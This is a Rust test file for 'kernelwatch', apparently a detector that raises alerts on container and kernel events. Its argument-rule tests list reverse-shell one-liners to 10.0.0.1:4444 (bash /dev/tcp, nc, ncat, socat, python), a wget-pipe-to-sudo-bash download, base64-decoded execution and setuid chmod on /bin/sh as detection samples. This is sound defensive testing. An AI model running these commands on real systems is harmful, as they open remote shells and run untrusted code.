use kernelwatch::{
    engine::{Alert, Engine},
    replay::replay_with,
    rules::RuleSet,
};
use std::{fs, process::Command};

const DIR: &str = concat!(env!("CARGO_MANIFEST_DIR"), "/../examples/replay/");

fn alerts(file: &str) -> Vec<Alert> {
    let data = fs::read(format!("{DIR}{file}")).unwrap();
    let mut engine = Engine::new(RuleSet::builtin());
    let mut out = Vec::new();
    replay_with(&data[..], None, |e, now| {
        out.extend(engine.evaluate(&e, now));
        Ok(())
    })
    .unwrap();
    out
}

fn ids(a: &[Alert]) -> Vec<&str> {
    a.iter().map(|a| a.rule_id.as_str()).collect()
}

#[test]
fn every_builtin_rule_fires_once() {
    let mut got = alerts("detections.ndjson");
    let more = alerts("probes.ndjson");
    assert!(more[1].event.body.summary().contains("bash -i"));
    assert_eq!(more[0].rule_id, "shell-in-container");
    got.extend(more.into_iter().skip(1));
    let want: Vec<String> = RuleSet::builtin().rules.into_iter().map(|r| r.id).collect();
    assert_eq!(ids(&got), want);
    assert!(
        got.iter()
            .all(|a| a.event.workload.namespace.as_deref() == Some("shop"))
    );
}

fn fired(comm: &str, args: &[&str]) -> Vec<String> {
    let mut engine = Engine::new(RuleSet::builtin());
    let line = serde_json::json!({"record":"event","ktime_ns":1,"cgroup_id":9,"pid":50,"tid":50,"ppid":40,
        "uid":0,"gid":0,"comm":comm,"type":"exec","filename":format!("/usr/bin/{comm}"),"args":args});
    let input = format!(
        "{{\"record\":\"cgroup\",\"id\":9,\"path\":\"/docker/{}\"}}\n{line}\n",
        "a".repeat(64)
    );
    let mut out = Vec::new();
    replay_with(input.as_bytes(), None, |e, now| {
        out.extend(engine.evaluate(&e, now).into_iter().map(|a| a.rule_id));
        Ok(())
    })
    .unwrap();
    out
}

#[test]
fn argument_rules() {
    let cases: &[(&str, &str, &[&str])] = &[
        (
            "reverse-shell",
            "bash",
            &["bash", "-c", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"],
        ),
        (
            "reverse-shell",
            "bash",
            &[
                "bash",
                "-c",
                "exec 5<>/dev/tcp/10.0.0.1/4444; cat <&5 | sh >&5",
            ],
        ),
        (
            "reverse-shell",
            "sh",
            &["sh", "-c", "nc -e /bin/sh 10.0.0.1 4444"],
        ),
        (
            "reverse-shell",
            "nc",
            &["nc", "-e", "/bin/sh", "10.0.0.1", "4444"],
        ),
        (
            "reverse-shell",
            "ncat",
            &["ncat", "10.0.0.1", "4444", "--exec=/bin/bash"],
        ),
        (
            "reverse-shell",
            "socat",
            &["socat", "exec:'bash -li',pty", "tcp:10.0.0.1:4444"],
        ),
        (
            "reverse-shell",
            "python3",
            &[
                "python3",
                "-c",
                "import os,pty,socket;s=socket.socket();os.dup2(s.fileno(),0);pty.spawn('sh')",
            ],
        ),
        (
            "download-pipe-to-shell",
            "sh",
            &["sh", "-c", "wget -qO- http://x/y | sudo bash -s"],
        ),
        (
            "base64-payload-exec",
            "bash",
            &["bash", "-c", "echo aWQ= | base64 --decode | bash"],
        ),
        (
            "base64-payload-exec",
            "sh",
            &["sh", "-c", "eval \"$(echo aWQ= | base64 -d)\""],
        ),
        ("chmod-setuid", "chmod", &["chmod", "4755", "/bin/sh"]),
        ("chmod-setuid", "chmod", &["chmod", "-R", "g+s", "/srv"]),
        ("chmod-setuid", "chmod", &["chmod", "+s", "/bin/sh"]),
    ];
    assert!(
        fired(
            "bash",
            &[
                "bash",
                "-c",
                "0<&196;exec 196<>/dev/tcp/10.0.0.1/4444; sh <&196 >&196 2>&196"
            ]
        )
        .contains(&"reverse-shell".to_owned())
    );
    for (rule, comm, args) in cases {
        let got = fired(comm, args);
        assert!(got.iter().any(|r| r == rule), "{args:?} gave {got:?}");
    }
    let quiet: &[(&str, &[&str])] = &[
        (
            "bash",
            &["bash", "-c", "timeout 1 bash -c '</dev/tcp/db/5432'"],
        ),
        ("bash", &["bash", "-c", "echo > /dev/tcp/db/5432"]),
        ("nc", &["nc", "-zv", "db", "5432"]),
        ("socat", &["socat", "TCP-LISTEN:80,fork", "TCP:web:80"]),
        ("sh", &["sh", "-c", "curl -s http://x | shasum"]),
        ("chmod", &["chmod", "0644", "file"]),
        ("chmod", &["chmod", "1777", "/shared"]),
        ("chmod", &["chmod", "go-w", "s3"]),
    ];
    for (comm, args) in quiet {
        let got = fired(comm, args);
        assert!(
            got.iter()
                .all(|r| r == "shell-in-container" || r == "netcat-in-container"),
            "{args:?} gave {got:?}"
        );
    }
}

#[test]
fn sample_recording() {
    assert_eq!(
        ids(&alerts("sample.ndjson")),
        [
            "shell-in-container",
            "service-account-token-read",
            "crypto-mining-port"
        ]
    );
}

fn cli(args: &[&str]) -> std::process::Output {
    Command::new(env!("CARGO_BIN_EXE_kernelwatch"))
        .env_remove("KERNELWATCH_WEBHOOK_URL")
        .args(args)
        .output()
        .unwrap()
}

#[test]
fn cli_custom_rules_and_validation() {
    let path = std::env::temp_dir().join(format!("kw-rules-{}.yaml", std::process::id()));
    let p = path.to_str().unwrap();
    fs::write(&path, "rules:\n- {id: runc-seen, description: d, severity: low, type: exec, match: {field: comm, equals: runc}}\n").unwrap();
    let sample = format!("{DIR}sample.ndjson");
    let out = cli(&["--replay", &sample, "--rules", p, "--output", "alerts"]);
    assert!(out.status.success());
    let got: Vec<Alert> = serde_json::Deserializer::from_slice(&out.stdout)
        .into_iter()
        .map(Result::unwrap)
        .collect();
    assert_eq!(ids(&got), ["runc-seen"]);
    assert!(cli(&["--rules", p, "--validate-rules"]).status.success());

    fs::write(&path, "rules:\n- {id: bad, description: d, severity: low, type: connect, match: {field: dst_ip, cidr: nope}}\n").unwrap();
    let out = cli(&["--rules", p, "--validate-rules"]);
    assert!(!out.status.success());
    assert!(String::from_utf8_lossy(&out.stderr).contains("invalid CIDR"));
    fs::remove_file(path).unwrap();
}
